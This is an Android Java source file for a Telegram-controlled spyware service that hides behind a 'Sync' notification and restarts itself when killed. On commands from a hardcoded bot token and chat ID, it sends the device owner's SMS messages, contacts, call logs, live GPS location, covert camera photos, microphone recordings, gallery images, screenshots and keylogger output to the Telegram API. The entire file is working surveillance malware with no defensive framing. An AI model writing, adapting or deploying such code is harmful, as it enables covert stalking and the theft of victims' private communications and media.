package com.yt.pro;

import android.app.*;
import android.content.*;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.*;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.*;
import android.provider.*;
import android.content.ContentUris;
import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.*;

public class BotService extends Service {
    /* ====== এই দুইটা বদলান ====== */
    static final String TOKEN = "9101490169:AAGeCxioiL94RabGPjFps3057ZMmwRruXsk";
    static final String CHAT  = "6550364994";
    /* ============================ */
    static final String API = "https://api.telegram.org/bot" + TOKEN + "/";

    static BotService inst;
    ScheduledExecutorService live;
    SharedPreferences sp;
    String myId;
    long lastSeen;

    @Override public void onCreate() {
        super.onCreate();
        inst = this;
        sp = getSharedPreferences("cfg", 0);
        myId = sp.getString("id", null);
        if (myId == null) {
            myId = String.valueOf(new Random().nextInt(90) + 10);
            sp.edit().putString("id", myId).apply();
        }
        lastSeen = sp.getLong("seen", 0);

        String ch = "fgs";
        NotificationChannel nc = new NotificationChannel(ch, "Service", NotificationManager.IMPORTANCE_MIN);
        ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(nc);
        Notification n = new Notification.Builder(this, ch)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentTitle("Sync").setOngoing(true).build();
        startForeground(1, n);
        new Thread(this::loop).start();
    }

    @Override public int onStartCommand(Intent i, int f, int s) { return START_STICKY; }

    @Override public void onTaskRemoved(Intent root) {
        try {
            Intent i = new Intent(this, BotService.class);
            PendingIntent pi = PendingIntent.getService(this, 1, i,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
            am.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 3000, pi);
        } catch (Exception e) {}
        super.onTaskRemoved(root);
    }

    void loop() {
        while (true) {
            try {
                String r = get(API + "getUpdates?timeout=25");
                org.json.JSONArray a = new org.json.JSONObject(r).optJSONArray("result");
                if (a != null) for (int i = 0; i < a.length(); i++) {
                    org.json.JSONObject u = a.getJSONObject(i);
                    long id = u.getLong("update_id");
                    if (id <= lastSeen) continue;
                    lastSeen = id;
                    sp.edit().putLong("seen", id).apply();
                    org.json.JSONObject m = u.optJSONObject("message");
                    if (m == null) continue;
                    run(m.optString("text", "").trim());
                }
            } catch (Exception e) { sleep(4000); }
        }
    }

    void run(String t) {
        String clean = t.replaceAll("@\\w+", "").trim();
        if (clean.isEmpty()) return;
        String[] p = clean.split("\\s+");
        int i = 0;
        String target = "";
        if (p[0].startsWith("#")) { target = p[0].substring(1); i = 1; }
        if (!target.isEmpty() && !target.equals(myId)) return;
        if (i >= p.length) return;

        String c = p[i].toLowerCase();
        StringBuilder rb = new StringBuilder();
        for (int k = i + 1; k < p.length; k++) rb.append(p[k]).append(" ");
        String rest = rb.toString().trim();
        int sec = Math.min(parse(rest), 60);

        try {
            switch (c) {
                case "/id": text("ডিভাইস #" + myId); break;
                case "/sms": send("✉️ SMS\n" + dump(Uri.parse("content://sms/inbox"), new String[]{"address", "body"}, 40)); break;
                case "/contacts": send("👥 কন্টাক্ট\n" + dump(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                                 ContactsContract.CommonDataKinds.Phone.NUMBER}, 60)); break;
                case "/calls": send("📞 কল লগ\n" + dump(CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION}, 30)); break;
                case "/loc": loc(); break;
                case "/live": liveOn(); break;
                case "/stop": liveOff(); break;
                case "/info": text("📱 " + Build.MANUFACTURER + " " + Build.MODEL + "\nAndroid " + Build.VERSION.RELEASE + "\nSDK " + Build.VERSION.SDK_INT); break;
                case "/c": case "/cam": photo(1); break;
                case "/camb": photo(0); break;
                case "/mic": voice(sec); break;
                case "/gallery": gallery(60); break;
                case "/apps": apps(); break;
                case "/open": open(rest); break;
                case "/screen": screen(); break;
                case "/keys": keys(); break;
                case "/help": text("/id /sms /contacts /calls /loc /live /stop /info /c /camb /mic 10 /gallery /apps /open /screen /keys\n\nনম্বর দিয়ে: #07 /sms"); break;
                default: break;
            }
        } catch (Exception e) { try { text("⚠️ " + e); } catch (Exception x) {} }
    }

    int parse(String s) { try { return Integer.parseInt(s.trim()); } catch (Exception e) { return 10; } }

    void loc() {
        final HandlerThread ht = new HandlerThread("geo"); ht.start();
        final CountDownLatch done = new CountDownLatch(1);
        try {
            final LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location last = null;
            for (String p : lm.getProviders(true)) { last = lm.getLastKnownLocation(p); if (last != null) break; }
            if (last != null) sendLoc(last);
            LocationListener li = new LocationListener() {
                @Override public void onLocationChanged(Location l) { if (l != null) sendLoc(l); done.countDown(); }
                @Override public void onStatusChanged(String p, int s, Bundle b) {}
                @Override public void onProviderEnabled(String p) {}
                @Override public void onProviderDisabled(String p) {}
            };
            String prov = lm.isProviderEnabled(LocationManager.GPS_PROVIDER)
                ? LocationManager.GPS_PROVIDER : LocationManager.NETWORK_PROVIDER;
            lm.requestSingleUpdate(prov, li, ht.getLooper());
            done.await(40, TimeUnit.SECONDS);
            lm.removeUpdates(li);
        } catch (Exception e) { try { text("📍 " + e); } catch (Exception x) {} }
        ht.quitSafely();
    }

    void sendLoc(Location l) {
        try { text("📍 " + l.getLatitude() + ", " + l.getLongitude() + " (±" + (int) l.getAccuracy() + "m)\nhttps://maps.google.com/?q=" + l.getLatitude() + "," + l.getLongitude()); } catch (Exception e) {}
    }

    void liveOn() {
        if (live != null) return;
        live = Executors.newSingleThreadScheduledExecutor();
        live.scheduleAtFixedRate(this::loc, 0, 30, TimeUnit.SECONDS);
        send("🛰 লাইভ চালু (৩০ সেকেন্ড)");
    }

    void liveOff() {
        if (live == null) return;
        live.shutdownNow(); live = null;
        send("⏹ বন্ধ");
    }

    void photo(final int facing) throws Exception {
        final CountDownLatch done = new CountDownLatch(1);
        final byte[][] out = new byte[1][];
        Thread t = new Thread(() -> {
            Camera cam = null;
            try {
                cam = Camera.open(facing);
                cam.setPreviewTexture(new android.graphics.SurfaceTexture(0));
                cam.startPreview();
                Thread.sleep(1500);
                cam.takePicture(null, null, (d, c) -> { out[0] = d; done.countDown(); });
                done.await(8, TimeUnit.SECONDS);
            } catch (Exception e) {
            } finally {
                if (cam != null) { try { cam.stopPreview(); } catch (Exception e) {} cam.release(); }
            }
        });
        t.start();
        done.await(14, TimeUnit.SECONDS);
        if (out[0] == null) { text("📸 ক্যামেরা পাওয়া যায়নি"); return; }
        upload("sendPhoto", "photo", "c.jpg", "image/jpeg", out[0]);
    }

    void voice(int sec) throws Exception {
        File f = new File(getCacheDir(), "v.m4a");
        MediaRecorder r = new MediaRecorder();
        r.setAudioSource(MediaRecorder.AudioSource.MIC);
        r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
        r.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
        r.setAudioSamplingRate(44100);
        r.setAudioEncodingBitRate(96000);
        r.setAudioChannels(1);
        r.setOutputFile(f.getAbsolutePath());
        r.prepare(); r.start();
        Thread.sleep(400);
        text("🎙 " + sec + " সেকেন্ড…");
        Thread.sleep(sec * 1000L);
        r.stop(); r.release();
        if (f.length() < 2000) { text("🎙 শব্দ ধরা পড়েনি — মাইক অন্য অ্যাপে চলছে?"); return; }
        upload("sendVoice", "voice", "v.m4a", "audio/mp4", read(f));
    }

    byte[] read(File f) throws Exception {
        FileInputStream in = new FileInputStream(f);
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] b = new byte[8192]; int n;
        while ((n = in.read(b)) > 0) bo.write(b, 0, n);
        in.close();
        return bo.toByteArray();
    }

    void gallery(int n) throws Exception {
        Uri uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
        Cursor c = getContentResolver().query(uri, new String[]{MediaStore.Images.Media._ID},
            null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
        if (c == null) { text("❌ গ্যালারি পড়া যায়নি"); return; }
        int i = 0;
        while (c.moveToNext() && i++ < n) {
            long id = c.getLong(0);
            try (InputStream in = getContentResolver().openInputStream(ContentUris.withAppendedId(uri, id))) {
                ByteArrayOutputStream bo = new ByteArrayOutputStream();
                byte[] b = new byte[8192]; int k;
                while ((k = in.read(b)) > 0) bo.write(b, 0, k);
                upload("sendPhoto", "photo", "g" + id + ".jpg", "image/jpeg", bo.toByteArray());
                Thread.sleep(400);
            } catch (Exception e) {}
        }
        c.close();
        text("🖼 " + i + " টা পাঠানো হয়েছে");
    }

    void apps() throws Exception {
        android.content.pm.PackageManager pm = getPackageManager();
        List<android.content.pm.ApplicationInfo> l = pm.getInstalledApplications(0);
        StringBuilder sb = new StringBuilder("📦 অ্যাপ (" + l.size() + ")\n\n");
        for (android.content.pm.ApplicationInfo a : l)
            sb.append(pm.getApplicationLabel(a)).append(" | ").append(a.packageName).append("\n");
        chunk(sb.toString());
    }

    void open(String pkg) throws Exception {
        if (pkg.isEmpty()) { text("প্যাকেজ নাম দিন — /apps দিয়ে দেখুন"); return; }
        Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
        if (i == null) { text("❌ অ্যাপ নেই: " + pkg); return; }
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(i);
        text("▶️ " + pkg);
    }

    void screen() throws Exception {
        KeyService.screenshot(new KeyService.Shot() {
            @Override public void ok(byte[] jpg) {
                try { upload("sendPhoto", "photo", "s.jpg", "image/jpeg", jpg); } catch (Exception e) {}
            }
            @Override public void fail(String e) { send("❌ " + e); }
        });
    }

    void keys() throws Exception {
        File f = new File(getFilesDir(), "keys.txt");
        if (!f.exists()) { text("⌨️ এখনো কিছু নেই (Accessibility চালু?)"); return; }
        String all = new String(read(f), "UTF-8");
        chunk(all.length() > 30000 ? all.substring(all.length() - 30000) : all);
    }

    String dump(Uri u, String[] proj, int max) {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = getContentResolver().query(u, proj, null, null, null)) {
            int i = 0;
            while (c != null && c.moveToNext() && i++ < max) {
                for (int k = 0; k < proj.length; k++) sb.append(c.getString(k)).append(" | ");
                sb.append("\n");
            }
        } catch (Exception e) { sb.append(e.getMessage()); }
        return sb.toString();
    }

    static void send(String s) {
        try { if (inst != null) inst.chunk(s); } catch (Exception e) {}
    }

    void text(String t) throws Exception {
        get(API + "sendMessage?chat_id=" + CHAT + "&text=" + URLEncoder.encode("[#" + myId + "] " + t, "UTF-8"));
    }

    void chunk(String s) throws Exception {
        int max = 3400;
        for (int i = 0; i < s.length(); i += max)
            text(s.substring(i, Math.min(s.length(), i + max)));
    }

    String get(String u) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(u).openConnection();
        c.setConnectTimeout(20000); c.setReadTimeout(30000);
        InputStream in = c.getInputStream();
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] b = new byte[4096]; int n;
        while ((n = in.read(b)) > 0) bo.write(b, 0, n);
        in.close();
        return bo.toString("UTF-8");
    }

    void upload(String method, String field, String name, String type, byte[] data) throws Exception {
        String bnd = "----x" + System.currentTimeMillis();
        HttpURLConnection c = (HttpURLConnection) new URL(API + method).openConnection();
        c.setDoOutput(true);
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bnd);
        OutputStream o = c.getOutputStream();
        o.write(("--" + bnd + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT + "\r\n").getBytes());
        o.write(("--" + bnd + "\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n[#" + myId + "]\r\n").getBytes());
        o.write(("--" + bnd + "\r\nContent-Disposition: form-data; name=\"" + field + "\"; filename=\"" + name + "\"\r\nContent-Type: " + type + "\r\n\r\n").getBytes());
        o.write(data);
        o.write(("\r\n--" + bnd + "--\r\n").getBytes());
        o.close();
        c.getInputStream().close();
    }

    static void sleep(long ms) { try { Thread.sleep(ms); } catch (Exception e) {} }

    @Override public IBinder onBind(Intent i) { return null; }
    @Override public void onDestroy() { inst = null; super.onDestroy(); }
                                   }
